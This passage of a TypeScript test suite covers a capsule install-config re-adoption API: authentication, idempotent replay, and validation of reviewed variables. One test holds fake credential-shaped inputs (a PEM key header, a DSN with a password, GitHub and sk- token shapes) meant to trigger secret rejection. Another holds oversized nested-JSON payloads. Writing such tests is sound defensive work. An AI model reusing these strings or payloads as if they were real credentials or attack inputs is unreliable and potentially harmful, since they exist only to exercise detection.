  const fixture = await reAdoptionRouteFixture("route");
  const previousOidcGrantUpdatedAt =
    Date.parse(fixture.baseInstallConfig.updatedAt) + 60_000;
  await fixture.accountStore.saveOidcClient({
    clientId: "tko_existing_re_adoption_route",
    capsuleId: fixture.seeded.capsule.id,
    namespacePath: "identity.oidc",
    issuerUrl: "https://app.takosumi.com",
    redirectUris: [`${TAKOS_PUBLIC_ORIGIN}${TAKOS_CALLBACK_PATH}`],
    allowedScopes: TAKOS_SCOPES,
    subjectMode: "pairwise",
    tokenEndpointAuthMethod: "none",
    createdAt: previousOidcGrantUpdatedAt - 60_000,
    updatedAt: previousOidcGrantUpdatedAt,
  });
  expect(
    (await fixture.operations.capsules.listSharedInstallConfigs({
      includeInternal: false,
    })).map((config) => config.id),
  ).toContain(fixture.baseInstallConfig.id);
  const path = `/api/v1/capsules/${fixture.seeded.capsule.id}`;
  const unauthenticated = request("GET", path);
  expect(
    (
      await handleControlRoute({
        request: unauthenticated.request,
        url: unauthenticated.url,
        store: fixture.accountStore,
        operations: fixture.operations,
      })
    )?.status,
  ).toBe(401);
  await controlJson(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.foreignCookie,
      method: "GET",
      path,
    },
    403,
  );

  const authorityGuard = await readReAdoptionGuard(fixture);
  const body = reAdoptionBody(fixture, authorityGuard);
  const adopted = await controlJson<{
    readonly capsule: {
      readonly installConfigId: string;
      readonly updatedAt: string;
    };
    readonly installConfigReAdoption: {
      readonly replayed: boolean;
      readonly targetInstallConfigId: string;
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path: `${path}/install-config-re-adoptions`,
      headers: { "idempotency-key": "re-adopt-route-v1" },
      body,
    },
    200,
  );
  expect(adopted.installConfigReAdoption.replayed).toBe(false);

  const publicTarget = await controlJson<{
    readonly installConfig: InstallConfig;
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: `/api/v1/capsule-configs/${adopted.installConfigReAdoption.targetInstallConfigId}`,
    },
    200,
  );
  expect(publicTarget.installConfig.variableMapping.public_url).toBe(
    TAKOS_PUBLIC_ORIGIN,
  );
  expect(
    publicTarget.installConfig.installExperience?.projections,
  ).toBeUndefined();
  expect(Date.parse(publicTarget.installConfig.updatedAt)).toBe(
    Date.parse(fixture.baseInstallConfig.updatedAt) + 1,
  );

  await Bun.sleep(5);
  const currentClient = fixture.accountStore.findOidcClient(
    "tko_existing_re_adoption_route",
  );
  if (!currentClient) throw new Error("seeded OIDC client is missing");
  await fixture.accountStore.saveOidcClient({
    ...currentClient,
    updatedAt: currentClient.updatedAt + 120_000,
  });
  const replay = await controlJson<typeof adopted>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path: `${path}/install-config-re-adoptions`,
      headers: { "idempotency-key": "re-adopt-route-v1" },
      body,
    },
    200,
  );
  expect(replay.installConfigReAdoption).toMatchObject({
    replayed: true,
    targetInstallConfigId:
      adopted.installConfigReAdoption.targetInstallConfigId,
  });
  expect(
    (
      await fixture.operations.capsules.getInstallConfig(
        adopted.installConfigReAdoption.targetInstallConfigId,
      )
    ).updatedAt,
  ).toBe(publicTarget.installConfig.updatedAt);

  const activity = await controlJson<{
    readonly events: readonly {
      readonly action: string;
      readonly createdAt: string;
      readonly metadata: Readonly<Record<string, unknown>>;
    }[];
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: `/api/v1/workspaces/${fixture.seeded.workspace.id}/activity`,
    },
    200,
  );
  const rebound = activity.events.filter(
    (event) => event.action === "capsule.install_config_rebound",
  );
  expect(rebound).toHaveLength(1);
  expect(rebound[0]?.createdAt).toBe(adopted.capsule.updatedAt);
  expect(JSON.stringify(rebound)).not.toContain("token=");

  await controlJson(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path: `${path}/install-config-re-adoptions`,
      headers: { "idempotency-key": "re-adopt-stale-guard" },
      body,
    },
    409,
  );
  await controlJson(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path: `${path}/install-config-re-adoptions`,
      headers: { "idempotency-key": "re-adopt-bad-reason" },
      body: { ...body, reason: "bad\nreason" },
    },
    400,
  );

});

test("re-adoption re-derives Capsule-owned variables while preserving reviewed user inputs", async () => {
  const fixture = await reAdoptionRouteFixture("reviewed-values", {
    currentVariableMapping: {
      project_name: "stale-project-name",
      public_url: "https://reviewed.example.test",
      cloudflare: {
        account_id: "reviewed-account",
        workers_subdomain: "reviewed-workers",
      },
      takosumi_accounts_url: "https://accounts.example.test",
      takosumi_accounts_issuer_url: "https://accounts.example.test",
      takosumi_accounts_client_id: "reviewed-client",
      takosumi_accounts_redirect_uri:
        "https://reviewed.example.test/auth/oidc/callback",
    },
    repositoryInputs: [
      {
        name: "project_name",
        source: { kind: "capsule_name" },
        type: "string",
        label: { ja: "サービス名", en: "Service name" },
      },
      {
        name: "public_url",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "公開URL", en: "Public URL" },
      },
      {
        name: "cloudflare",
        source: { kind: "user" },
        type: "json",
        required: true,
        label: { ja: "Cloudflare", en: "Cloudflare" },
      },
      {
        name: "takosumi_accounts_url",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "Accounts URL", en: "Accounts URL" },
      },
      {
        name: "takosumi_accounts_issuer_url",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "Accounts issuer", en: "Accounts issuer" },
      },
      {
        name: "takosumi_accounts_client_id",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "Accounts client", en: "Accounts client" },
      },
      {
        name: "takosumi_accounts_redirect_uri",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "Accounts redirect", en: "Accounts redirect" },
      },
    ],
  });
  const authorityGuard = await readReAdoptionGuard(fixture);
  const path =
    `/api/v1/capsules/${fixture.seeded.capsule.id}/install-config-re-adoptions`;
  const body = reAdoptionBody(fixture, authorityGuard);
  const adopted = await controlJson<{
    readonly capsule: { readonly installConfigId: string };
    readonly installConfigReAdoption: {
      readonly replayed: boolean;
      readonly targetInstallConfigId: string;
      readonly targetInstallConfigDigest: string;
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-reviewed-values-v1" },
      body,
    },
    200,
  );
  expect(adopted.installConfigReAdoption.replayed).toBe(false);

  const target = await fixture.operations.capsules.getInstallConfig(
    adopted.installConfigReAdoption.targetInstallConfigId,
  );
  expect(target.variableMapping).toEqual({
    project_name: "takos-reviewed-values",
    public_url: "https://reviewed.example.test",
    cloudflare: {
      account_id: "reviewed-account",
      workers_subdomain: "reviewed-workers",
    },
    takosumi_accounts_url: "https://accounts.example.test",
    takosumi_accounts_issuer_url: "https://accounts.example.test",
    takosumi_accounts_client_id: "reviewed-client",
    takosumi_accounts_redirect_uri:
      "https://reviewed.example.test/auth/oidc/callback",
  });
  expect(adopted.capsule.installConfigId).toBe(target.id);
  const targetBeforeReplay = { ...target };

  const replay = await controlJson<typeof adopted>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-reviewed-values-v1" },
      body,
    },
    200,
  );
  expect(replay.installConfigReAdoption).toMatchObject({
    replayed: true,
    targetInstallConfigId: target.id,
    targetInstallConfigDigest:
      adopted.installConfigReAdoption.targetInstallConfigDigest,
  });
  expect(
    await fixture.operations.capsules.getInstallConfig(target.id),
  ).toEqual(targetBeforeReplay);
});

test("re-adoption replaces the complete reviewed user-variable set without changing current state", async () => {
  const fixture = await reAdoptionRouteFixture("reviewed-replacement", {
    currentVariableMapping: {
      feature_enabled: false,
      provisioning_acknowledgement: "I accept the initial provisioning path",
    },
    repositoryInputs: [
      {
        name: "public_url",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "公開URL", en: "Public URL" },
      },
      {
        name: "feature_enabled",
        source: { kind: "user" },
        type: "boolean",
        required: true,
        label: { ja: "機能", en: "Feature" },
      },
      {
        name: "provisioning_acknowledgement",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "確認", en: "Acknowledgement" },
      },
    ],
  });
  const recovery = await seedRouteCommittedPostApplyRecovery(
    fixture,
    "reviewed-replacement",
  );
  const capsuleBefore = recovery.current;
  const originalStateVersion = recovery.stateVersion;

  const authorityGuard = await readReAdoptionGuard(fixture);
  const path =
    `/api/v1/capsules/${capsuleBefore.id}/install-config-re-adoptions`;
  const reviewedUserVariables = {
    public_url: TAKOS_PUBLIC_ORIGIN,
    feature_enabled: true,
    provisioning_acknowledgement: "",
  };
  const requestBody = {
    ...reAdoptionBody(fixture, authorityGuard),
    reviewedUserVariables,
  };
  const adopted = await controlJson<{
    readonly capsule: {
      readonly id: string;
      readonly installConfigId: string;
      readonly currentStateVersionId?: string;
      readonly currentStateGeneration: number;
    };
    readonly installConfigReAdoption: {
      readonly replayed: boolean;
      readonly targetInstallConfigId: string;
      readonly sourceSnapshotId: string;
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-reviewed-replacement-v1" },
      body: requestBody,
    },
    200,
  );

  expect(adopted.installConfigReAdoption.replayed).toBe(false);
  expect(adopted.installConfigReAdoption.sourceSnapshotId).toBe(
    fixture.seeded.snapshot.id,
  );
  expect(adopted.capsule).toMatchObject({
    id: capsuleBefore.id,
    currentStateVersionId: originalStateVersion.id,
    currentStateGeneration: originalStateVersion.generation,
  });
  const target = await fixture.operations.capsules.getInstallConfig(
    adopted.installConfigReAdoption.targetInstallConfigId,
  );
  expect(target.variableMapping).toEqual(reviewedUserVariables);
  expect(target.internal?.sourceSnapshotId).toBe(fixture.seeded.snapshot.id);
  expect(await fixture.deployStore.getStateVersion(originalStateVersion.id))
    .toEqual(originalStateVersion);
  expect(fixture.runner.planJobs).toHaveLength(0);
  expect(fixture.runner.applyJobs).toHaveLength(0);

  const targetBeforeReplay = { ...target };
  const replay = await controlJson<typeof adopted>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-reviewed-replacement-v1" },
      body: requestBody,
    },
    200,
  );
  expect(replay.installConfigReAdoption).toMatchObject({
    replayed: true,
    targetInstallConfigId:
      adopted.installConfigReAdoption.targetInstallConfigId,
  });
  expect(
    await fixture.operations.capsules.getInstallConfig(target.id),
  ).toEqual(targetBeforeReplay);

  const changedReplay = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-reviewed-replacement-v1" },
      body: {
        ...requestBody,
        reviewedUserVariables: {
          ...reviewedUserVariables,
          feature_enabled: false,
        },
      },
    },
    409,
  );
  expect(changedReplay.error.code).toBe("idempotency_conflict");
  expect(await fixture.deployStore.getStateVersion(originalStateVersion.id))
    .toEqual(originalStateVersion);
});

test("re-adoption treats omitted optional user inputs as absent while preserving repeated values", async () => {
  const cases = [
    {
      suffix: "optional-never-set",
      currentVariableMapping: {},
      reviewedUserVariables: { public_url: TAKOS_PUBLIC_ORIGIN },
      expectedVariableMapping: { public_url: TAKOS_PUBLIC_ORIGIN },
    },
    {
      suffix: "optional-preserved",
      currentVariableMapping: { optional_note: "keep this value" },
      reviewedUserVariables: {
        public_url: TAKOS_PUBLIC_ORIGIN,
        optional_note: "keep this value",
      },
      expectedVariableMapping: {
        public_url: TAKOS_PUBLIC_ORIGIN,
        optional_note: "keep this value",
      },
    },
    {
      suffix: "optional-cleared",
      currentVariableMapping: { optional_note: "clear this value" },
      reviewedUserVariables: { public_url: TAKOS_PUBLIC_ORIGIN },
      expectedVariableMapping: { public_url: TAKOS_PUBLIC_ORIGIN },
    },
  ] as const;

  for (const currentCase of cases) {
    const fixture = await reAdoptionRouteFixture(currentCase.suffix, {
      currentVariableMapping: currentCase.currentVariableMapping,
      repositoryInputs: [
        {
          name: "public_url",
          source: { kind: "user" },
          type: "string",
          required: true,
          label: { ja: "公開URL", en: "Public URL" },
        },
        {
          name: "optional_note",
          source: { kind: "user" },
          type: "string",
          required: false,
          label: { ja: "任意メモ", en: "Optional note" },
        },
      ],
    });
    const authorityGuard = await readReAdoptionGuard(fixture);
    const adopted = await controlJson<{
      readonly installConfigReAdoption: {
        readonly targetInstallConfigId: string;
      };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path:
          `/api/v1/capsules/${fixture.seeded.capsule.id}/install-config-re-adoptions`,
        headers: {
          "idempotency-key": `re-adopt-${currentCase.suffix}-v1`,
        },
        body: {
          ...reAdoptionBody(fixture, authorityGuard),
          reviewedUserVariables: currentCase.reviewedUserVariables,
        },
      },
      200,
    );
    const target = await fixture.operations.capsules.getInstallConfig(
      adopted.installConfigReAdoption.targetInstallConfigId,
    );
    expect(target.variableMapping).toEqual(
      currentCase.expectedVariableMapping,
    );
    expect(fixture.runner.planJobs).toHaveLength(0);
    expect(fixture.runner.applyJobs).toHaveLength(0);
  }
});

test("re-adoption rejects missing-required or non-user reviewed-variable sets without persisting their values", async () => {
  const fixture = await reAdoptionRouteFixture("reviewed-set-rejections", {
    currentVariableMapping: {
      feature_enabled: false,
      provisioning_acknowledgement: "initial acknowledgement",
    },
    repositoryInputs: [
      {
        name: "public_url",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "公開URL", en: "Public URL" },
      },
      {
        name: "feature_enabled",
        source: { kind: "user" },
        type: "boolean",
        required: true,
        label: { ja: "機能", en: "Feature" },
      },
      {
        name: "provisioning_acknowledgement",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "確認", en: "Acknowledgement" },
      },
      {
        name: "capsule_identity",
        source: { kind: "capsule_name" },
        type: "string",
        label: { ja: "Capsule", en: "Capsule" },
      },
      {
        name: "module_mode",
        source: { kind: "module_default" },
        type: "string",
        label: { ja: "Module mode", en: "Module mode" },
      },
      {
        name: "bootstrap_secret",
        source: { kind: "user" },
        type: "string",
        required: true,
        secret: true,
        label: { ja: "Secret", en: "Secret" },
      },
    ],
  });
  const capsuleBefore = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const configIdsBefore = (
    await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
  ).map((config) => config.id).sort();
  const authorityGuard = await readReAdoptionGuard(fixture);
  const path =
    `/api/v1/capsules/${capsuleBefore.id}/install-config-re-adoptions`;
  const complete = {
    public_url: TAKOS_PUBLIC_ORIGIN,
    feature_enabled: true,
    provisioning_acknowledgement: "",
  };
  const secret = "do-not-persist-reviewed-sensitive-value";
  const attempts = [
    {
      key: "unknown",
      reviewedUserVariables: { ...complete, unknown_input: "unsupported" },
    },
    {
      key: "omitted",
      reviewedUserVariables: {
        public_url: complete.public_url,
        feature_enabled: complete.feature_enabled,
      },
    },
    {
      key: "capsule-owned",
      reviewedUserVariables: {
        ...complete,
        capsule_identity: "caller-must-not-derive-this",
      },
    },
    {
      key: "module-default",
      reviewedUserVariables: { ...complete, module_mode: "caller-override" },
    },
    {
      key: "secret",
      reviewedUserVariables: { ...complete, bootstrap_secret: secret },
    },
  ] as const;

  for (const attempt of attempts) {
    const rejected = await controlJson<{
      readonly error: { readonly code: string; readonly message: string };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: {
          "idempotency-key": `re-adopt-reviewed-reject-${attempt.key}-v1`,
        },
        body: {
          ...reAdoptionBody(fixture, authorityGuard),
          reviewedUserVariables: attempt.reviewedUserVariables,
        },
      },
      409,
    );
    expect(rejected.error.code).toBe("failed_precondition");
    expect(JSON.stringify(rejected)).not.toContain(secret);
  }

  expect(
    await fixture.operations.capsules.getCapsule(capsuleBefore.id),
  ).toEqual(capsuleBefore);
  expect(
    (
      await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
    ).map((config) => config.id).sort(),
  ).toEqual(configIdsBefore);
  expect(fixture.runner.capsuleSourceFileJobs).toHaveLength(0);
});

test("re-adoption rejects recursive secret-like reviewed material before digestible work", async () => {
  const materials = [
    {
      suffix: "pem-material",
      value: {
        nested: ["-----BEGIN ", "PRIVATE KEY-----", "\nfixture\n"].join(""),
      },
    },
    {
      suffix: "credential-dsn",
      value: {
        nested: ["postgres", "://fixture:password@db.example.test/app"].join(
          "",
        ),
      },
    },
    {
      suffix: "github-token",
      value: { nested: ["ghp", "_", "a".repeat(24)].join("") },
    },
    {
      suffix: "api-token",
      value: { nested: [["sk", "-", "b".repeat(24)].join("")] },
    },
    {
      suffix: "nested-secret-key",
      value: { nested: { apiToken: "fixture-sensitive-material" } },
    },
  ] as const;

  for (const material of materials) {
    const fixture = await reAdoptionRouteFixture(material.suffix, {
      repositoryInputs: [
        {
          name: "public_url",
          source: { kind: "user" },
          type: "string",
          required: true,
          label: { ja: "公開URL", en: "Public URL" },
        },
        {
          name: "settings",
          source: { kind: "user" },
          type: "json",
          required: false,
          label: { ja: "設定", en: "Settings" },
        },
      ],
    });
    const capsuleBefore = await fixture.operations.capsules.getCapsule(
      fixture.seeded.capsule.id,
    );
    const configIdsBefore = (
      await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
    ).map((config) => config.id).sort();
    const authorityGuard = await readReAdoptionGuard(fixture);
    const rejected = await controlJson<{
      readonly error: { readonly code: string };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path:
          `/api/v1/capsules/${capsuleBefore.id}/install-config-re-adoptions`,
        headers: {
          "idempotency-key": `re-adopt-${material.suffix}-v1`,
        },
        body: {
          ...reAdoptionBody(fixture, authorityGuard),
          reviewedUserVariables: {
            public_url: TAKOS_PUBLIC_ORIGIN,
            settings: material.value,
          },
        },
      },
      400,
    );
    expect(rejected.error.code).toBe("invalid_request");
    expect(JSON.stringify(rejected)).not.toContain(JSON.stringify(material.value));
    expect(
      await fixture.operations.capsules.getCapsule(capsuleBefore.id),
    ).toEqual(capsuleBefore);
    expect(
      (
        await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
      ).map((config) => config.id).sort(),
    ).toEqual(configIdsBefore);
    expect(fixture.runner.capsuleSourceFileJobs).toHaveLength(0);
  }
});

test("re-adoption rejects base-policy collisions with explicit user variables before scanning", async () => {
  const fixture = await reAdoptionRouteFixture("base-user-collision", {
    baseVariableMapping: {
      public_url: "https://base-policy-must-not-win.example.test",
    },
  });
  const capsuleBefore = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const configIdsBefore = (
    await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
  ).map((config) => config.id).sort();
  const authorityGuard = await readReAdoptionGuard(fixture);
  const rejected = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path:
        `/api/v1/capsules/${capsuleBefore.id}/install-config-re-adoptions`,
      headers: { "idempotency-key": "re-adopt-base-user-collision-v1" },
      body: {
        ...reAdoptionBody(fixture, authorityGuard),
        reviewedUserVariables: {
          public_url: "https://reviewed-must-not-be-overwritten.example.test",
        },
      },
    },
    409,
  );
  expect(rejected.error).toBeDefined();
  expect(
    await fixture.operations.capsules.getCapsule(capsuleBefore.id),
  ).toEqual(capsuleBefore);
  expect(
    (
      await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
    ).map((config) => config.id).sort(),
  ).toEqual(configIdsBefore);
  expect(fixture.runner.capsuleSourceFileJobs).toHaveLength(0);
});

test("re-adoption bounds reviewed JSON depth, nodes, strings, and keys before hashing or scanning", async () => {
  const fixture = await reAdoptionRouteFixture("reviewed-json-bounds");
  const capsuleBefore = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const configIdsBefore = (
    await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
  ).map((config) => config.id).sort();
  const authorityGuard = await readReAdoptionGuard(fixture);
  const ordinaryBody = reAdoptionBody(fixture, authorityGuard);
  const requestPrefix = [
    `{"baseInstallConfigId":${JSON.stringify(ordinaryBody.baseInstallConfigId)}`,
    `,"sourceSnapshotId":${JSON.stringify(ordinaryBody.sourceSnapshotId)}`,
    `,"reason":${JSON.stringify(ordinaryBody.reason)}`,
    `,"expected":${JSON.stringify(ordinaryBody.expected)}`,
    `,"reviewedUserVariables":`,
  ].join("");
  const deeplyNestedValue = `${"[".repeat(15_000)}null${"]".repeat(15_000)}`;
  const wideValue = `[${Array.from({ length: 5_000 }, () => "null").join(",")}]`;
  const longStringValue = JSON.stringify("x".repeat(32 * 1_024 + 1));
  const longKeyValue = `{${JSON.stringify("k".repeat(257))}:null}`;

  for (const [suffix, value] of [
    ["depth", deeplyNestedValue],
    ["nodes", wideValue],
    ["string-bytes", longStringValue],
    ["key-bytes", longKeyValue],
  ] as const) {
    const rejected = await controlJson<{
      readonly error: { readonly code: string };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path:
          `/api/v1/capsules/${capsuleBefore.id}/install-config-re-adoptions`,
        headers: {
          "idempotency-key": `re-adopt-reviewed-json-${suffix}-v1`,
        },
        rawBody:
          `${requestPrefix}{"public_url":${value}}}`,
      },
      400,
    );
    expect(rejected.error.code).toBe("invalid_request");
  }

  expect(
    await fixture.operations.capsules.getCapsule(capsuleBefore.id),
  ).toEqual(capsuleBefore);
  expect(
    (
      await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
    ).map((config) => config.id).sort(),
  ).toEqual(configIdsBefore);
  expect(fixture.runner.capsuleSourceFileJobs).toHaveLength(0);
});

test("re-adoption keeps undeclared reviewed values fail-closed", async () => {
  const fixture = await reAdoptionRouteFixture("unknown-reviewed", {
    currentVariableMapping: {
      project_name: "stale-project-name",
      public_url: "https://reviewed.example.test",
      undeclared_value: "must-not-be-adopted",
    },
    repositoryInputs: [
      {
        name: "project_name",
        source: { kind: "capsule_name" },
        type: "string",
        label: { ja: "サービス名", en: "Service name" },
      },
      {
        name: "public_url",
        source: { kind: "user" },
        type: "string",
        required: true,
        label: { ja: "公開URL", en: "Public URL" },
      },
    ],
  });
  const authorityGuard = await readReAdoptionGuard(fixture);
  const path =
    `/api/v1/capsules/${fixture.seeded.capsule.id}/install-config-re-adoptions`;
  const rejected = await controlJson<{
    readonly error: { readonly code: string; readonly message: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-unknown-reviewed-v1" },
      body: reAdoptionBody(fixture, authorityGuard),
    },
    409,
  );
  expect(rejected.error).toMatchObject({
    code: "failed_precondition",
    message:
      'The reviewed value "undeclared_value" is not a declared user input.',
  });
  expect(
    (
      await fixture.deployStore.listInstallConfigs(
        fixture.seeded.capsule.workspaceId,
      )
    ).some((config) => config.internal?.reAdoption !== undefined),
  ).toBe(false);
});

test("re-adoption rejects the retired deployment profile field before durable mutation", async () => {
  const fixture = await reAdoptionRouteFixture("retired-profile-field");
  const capsuleBefore = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const configIdsBefore = (
    await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
  ).map((config) => config.id).sort();
  const authorityGuard = await readReAdoptionGuard(fixture);

  await controlJson(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path: `/api/v1/capsules/${capsuleBefore.id}/install-config-re-adoptions`,
      headers: { "idempotency-key": "re-adopt-retired-profile-field-v1" },
      body: {
        ...reAdoptionBody(fixture, authorityGuard),
        deploymentProfileKey: "retired-profile",
      },
    },
    400,
  );

  expect(
    await fixture.operations.capsules.getCapsule(capsuleBefore.id),
  ).toMatchObject({
    installConfigId: capsuleBefore.installConfigId,
    updatedAt: capsuleBefore.updatedAt,
  });
  expect(
    (
      await fixture.deployStore.listInstallConfigs(capsuleBefore.workspaceId)
    ).map((config) => config.id).sort(),
  ).toEqual(configIdsBefore);
});

test("re-adoption keeps the generic host default idempotent during management drain", async () => {
  const fixture = await reAdoptionRouteFixture("generic-host");
  const authorityGuard = await readReAdoptionGuard(fixture);
  const body = reAdoptionBody(fixture, authorityGuard);
  const path =
    `/api/v1/capsules/${fixture.seeded.capsule.id}/install-config-re-adoptions`;
  const call = () =>
    controlJson<{
      readonly installConfigReAdoption: {
        readonly replayed: boolean;
        readonly targetInstallConfigId: string;
      };
    }>(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "re-adopt-omitted-profile-v1" },
        body,
      },
      200,
    );

  const adopted = await call();
  const beforeReplay = await configurationAuthoritySnapshot(fixture);
  const planJobsBeforeReplay = fixture.runner.planJobs.length;
  await fixture.deployStore.beginWorkspaceDraining(fixture.seeded.workspace.id, {
    workspaceId: fixture.seeded.workspace.id,
    managementState: "active",
    managementEpoch: 1,
  });
  const replay = await call();
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(beforeReplay);
  expect(fixture.runner.planJobs).toHaveLength(planJobsBeforeReplay);
  expect(adopted.installConfigReAdoption.replayed).toBe(false);
  expect(replay.installConfigReAdoption).toMatchObject({
    replayed: true,
    targetInstallConfigId:
      adopted.installConfigReAdoption.targetInstallConfigId,
  });
});

test("re-adoption does not rebind a persisted target after a resumed Workspace epoch", async () => {
  const { database, fixture } = await d1ReAdoptionRouteFixture(
    "re-adoption-lost-target-management-epoch",
    {
      genericDefault: true,
      currentInstallConfig: {
        interfaceBlueprints: [configurationInstallingPrincipalBlueprint()],
      },
    },
  );
  const authorityGuard = await readReAdoptionGuard(fixture);
  const body = reAdoptionBody(fixture, authorityGuard);
  const path =
    `/api/v1/capsules/${fixture.seeded.capsule.id}/install-config-re-adoptions`;
  const before = await configurationAuthoritySnapshot(fixture);
  const capsules = fixture.operations.capsules as unknown as {
    createInstallConfigIfAbsent: typeof fixture.operations.capsules.createInstallConfigIfAbsent;
  };
  const original = capsules.createInstallConfigIfAbsent.bind(
    fixture.operations.capsules,
  );
  let loseAck = true;
  capsules.createInstallConfigIfAbsent = async (...args) => {
    const created = await original(...args);
    if (loseAck) {
      loseAck = false;
      throw new OpenTofuControllerError(
        "failed_precondition",
        "simulated re-adoption target acknowledgement loss before rebind",
      );
    }
    return created;
  };
  try {
    await controlJson(
      {
        operations: fixture.operations,
        store: fixture.accountStore,
        cookie: fixture.cookie,
        method: "POST",
        path,
        headers: { "idempotency-key": "re-adopt-lost-target-management-epoch-v1" },
        body,
      },
      409,
    );
  } finally {
    capsules.createInstallConfigIfAbsent = original;
  }
  expect(loseAck).toBe(false);
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(
    (
      await fixture.deployStore.listInstallConfigs(
        fixture.seeded.workspace.id,
      )
    ).filter(
      (config) => config.internal?.reAdoption?.capsuleId === fixture.seeded.capsule.id,
    ),
  ).toHaveLength(1);
  const planJobsBeforeRetry = fixture.runner.planJobs.length;

  await resumeD1WorkspaceAtEpoch3(database, fixture);

  const rejected = await controlJson<{
    readonly error: { readonly code: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-lost-target-management-epoch-v1" },
      body,
    },
    409,
  );
  expect(rejected.error).toBeDefined();
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
  expect(fixture.runner.planJobs).toHaveLength(planJobsBeforeRetry);
});

test("D1 re-adoption without interfaces seals durable JSON and remains observable after management resumes", async () => {
  const { database, fixture } = await d1ReAdoptionRouteFixture("no-interface-durable-seal", {
    genericDefault: true,
  });
  const authorityGuard = await readReAdoptionGuard(fixture);
  const request = {
    operations: fixture.operations,
    store: fixture.accountStore,
    cookie: fixture.cookie,
    method: "POST" as const,
    path: `/api/v1/capsules/${fixture.seeded.capsule.id}/install-config-re-adoptions`,
    headers: { "idempotency-key": "no-interface-durable-seal-v1" },
    body: {
      sourceSnapshotId: fixture.seeded.snapshot.id,
      reason: "Adopt the reviewed generic repository setup",
      expected: { authorityGuard },
    },
  };
  const adopted = await controlJson<{
    readonly installConfigReAdoption: {
      readonly replayed: boolean;
      readonly targetInstallConfigId: string;
      readonly targetInstallConfigDigest: string;
    };
  }>(request, 200);
  expect(adopted.installConfigReAdoption.replayed).toBe(false);
  const targetId = adopted.installConfigReAdoption.targetInstallConfigId;
  const target = await fixture.operations.capsules.getInstallConfig(targetId);
  expect(target.interfaceBlueprints).toBeUndefined();
  expect(Object.hasOwn(target, "workspaceManagementAuthority")).toBe(false);
  expect(await stableJsonDigest(target)).toBe(adopted.installConfigReAdoption.targetInstallConfigDigest);
  const before = await configurationAuthoritySnapshot(fixture);
  await resumeD1WorkspaceAtEpoch3(database, fixture);
  const replay = await controlJson<typeof adopted>(request, 200);
  expect(replay.installConfigReAdoption).toEqual({ ...adopted.installConfigReAdoption, replayed: true });
  expect(await configurationAuthoritySnapshot(fixture)).toEqual(before);
});

test("re-adoption resolves the generic host default without client selectors", async () => {
